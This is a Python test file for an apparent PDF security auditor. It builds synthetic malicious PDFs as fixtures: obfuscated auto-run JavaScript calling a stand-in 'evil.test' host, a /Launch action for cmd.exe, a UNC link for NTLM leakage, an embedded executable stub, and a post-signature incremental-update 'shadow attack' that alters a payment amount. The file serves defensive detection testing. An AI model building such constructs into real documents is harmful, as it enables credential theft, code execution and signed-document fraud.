"""Tests for security, shadow-attack, URI, embedded-file, metadata, and crypto analyzers."""

from pdf_lens.analyzers import audit_pdf
from pdf_lens.models import Severity
from pdf_lens.parser import parse_pdf_bytes
from tests.conftest import (
    append_incremental_update,
    make_minimal_pdf_with_content,
    make_stream,
)


def test_active_threats_js_launch_ntlm_and_embedded_exe():
    extra_objs = {
        3: (
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
            b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R /Annots [9 0 R] >>"
        ),
        6: b"<< /Type /Action /S /JavaScript /JS (eval(unescape('app.launchURL(\"https://evil.test\")'))) >>",
        7: b"<< /Type /Action /S /Launch /F (cmd.exe) >>",
        8: b"<< /Type /Catalog /Pages 2 0 R >>",  # unused
        9: b"<< /Type /Annot /Subtype /Link /Rect [10 10 100 30] /A << /S /URI /URI (\\\\\\\\10.0.0.5\\\\share\\\\leak) >> >>",
        10: b"<< /Type /Filespec /F (payload.exe) /EF << /F 11 0 R >> >>",
        11: make_stream(b"MZ\x90\x00\x03\x00\x00\x00PE_HEADER", compress=True),
    }
    pdf = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Click here) Tj ET",
        extra_catalog="/OpenAction 6 0 R /AA << /WC 7 0 R >>",
        extra_objects=extra_objs,
    )
    doc = parse_pdf_bytes(pdf)
    report = audit_pdf(doc)

    rule_ids = {f.rule_id for f in report.findings}
    assert "PDF-ACT-001" in rule_ids  # Launch
    assert "PDF-ACT-002" in rule_ids  # Obfuscated JS
    assert "PDF-ACT-003" in rule_ids  # OpenAction & AA
    assert "PDF-URI-001" in rule_ids  # UNC NTLM leak
    assert "PDF-EMB-001" in rule_ids  # Embedded MZ PE executable
    assert report.grade == "F"
    assert report.risk_score == 100
    assert report.embedded_artifacts[0].magic_type == "PE/COFF Executable (MZ)"


def test_shadow_attack_post_signature_incremental_update():
    # Signed Rev 0 has /ByteRange [0 100 200 <end-200>] covering exact Rev 0 length;
    # Then Rev 1 is appended after the signed byte range!
    placeholder_sig = b"<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached /ByteRange [0 100 200 999999] >>"
    base = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Pay $100) Tj ET",
        extra_objects={7: placeholder_sig},
    )
    # Fix ByteRange so it matches exact base PDF length: [0, 100, 200, len(base) - 200]
    exact_tail_len = len(base) - 200
    fixed_sig = (
        f"<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached "
        f"/ByteRange [0 100 200 {exact_tail_len:6d}] >>"
    ).encode("ascii")
    assert len(fixed_sig) == len(placeholder_sig)
    signed_base = base.replace(placeholder_sig, fixed_sig, 1)

    # First verify clean signed PDF has no PDF-SIG-001
    clean_rep = audit_pdf(parse_pdf_bytes(signed_base))
    assert not any(f.rule_id == "PDF-SIG-001" for f in clean_rep.findings)
    assert clean_rep.signatures[0].covers_full_file is True

    # Now append shadow-attack incremental update replacing page content (obj 4)
    tampered = append_incremental_update(
        signed_base,
        {4: make_stream(b"BT /F1 12 Tf 72 720 Td (Pay $99999) Tj ET", compress=True)},
        size_override=8,
    )
    tampered_rep = audit_pdf(parse_pdf_bytes(tampered))
    sig_findings = [f for f in tampered_rep.findings if f.rule_id == "PDF-SIG-001"]
    assert len(sig_findings) == 1
    assert sig_findings[0].severity == Severity.CRITICAL
    assert tampered_rep.signatures[0].covers_full_file is False
    assert (4, 0) in tampered_rep.signatures[0].modified_after_sig


def test_metadata_info_vs_xmp_discrepancy_and_path_leak():
    xmp_xml = (
        b'<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>'
        b'<x:xmpmeta xmlns:x="adobe:ns:meta/">'
        b'<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" '
        b'xmlns:dc="http://purl.org/dc/elements/1.1/" '
        b'xmlns:xmp="http://ns.adobe.com/xap/1.0/" '
        b'xmlns:pdf="http://ns.adobe.com/pdf/1.3/">'
        b'<rdf:Description rdf:about="">'
        b'<dc:creator><rdf:Seq><rdf:li>SecretAuthor</rdf:li></rdf:Seq></dc:creator>'
        b'<xmp:CreatorTool>C:\\Users\\jdoe\\Desktop\\draft.docx</xmp:CreatorTool>'
        b'<pdf:Producer>Acrobat Distiller</pdf:Producer>'
        b'</rdf:Description></rdf:RDF></x:xmpmeta>'
    )
    pdf = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Clean text) Tj ET",
        extra_catalog="/Metadata 7 0 R",
        extra_objects={7: make_stream(xmp_xml, compress=False, extra_dict="/Type /Metadata /Subtype /XML")},
        info_body=b"<< /Title (Public Memo) >>",  # /Author scrubbed from /Info, but leaked in XMP!
    )
    rep = audit_pdf(parse_pdf_bytes(pdf))
    rule_ids = {f.rule_id for f in rep.findings}
    assert "PDF-PRIV-001" in rule_ids
    assert "PDF-PRIV-002" in rule_ids
    assert rep.metadata_xmp["Author"] == "SecretAuthor"
    assert len(rep.metadata_discrepancies) >= 1


def test_weak_rc4_encryption_detection():
    pdf = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Test) Tj ET",
        extra_objects={7: b"<< /Filter /Standard /V 1 /R 2 /P -4 >>"},
    )
    # Attach /Encrypt 7 0 R in trailer by building directly
    from tests.conftest import build_classic_pdf

    enc_pdf = build_classic_pdf(
        {
            1: b"<< /Type /Catalog /Pages 2 0 R >>",
            2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>",
            7: b"<< /Filter /Standard /V 1 /R 2 /P -4 >>",
        },
        encrypt_obj=7,
    )
    rep = audit_pdf(parse_pdf_bytes(enc_pdf))
    assert any(f.rule_id == "PDF-CRYPTO-001" for f in rep.findings)
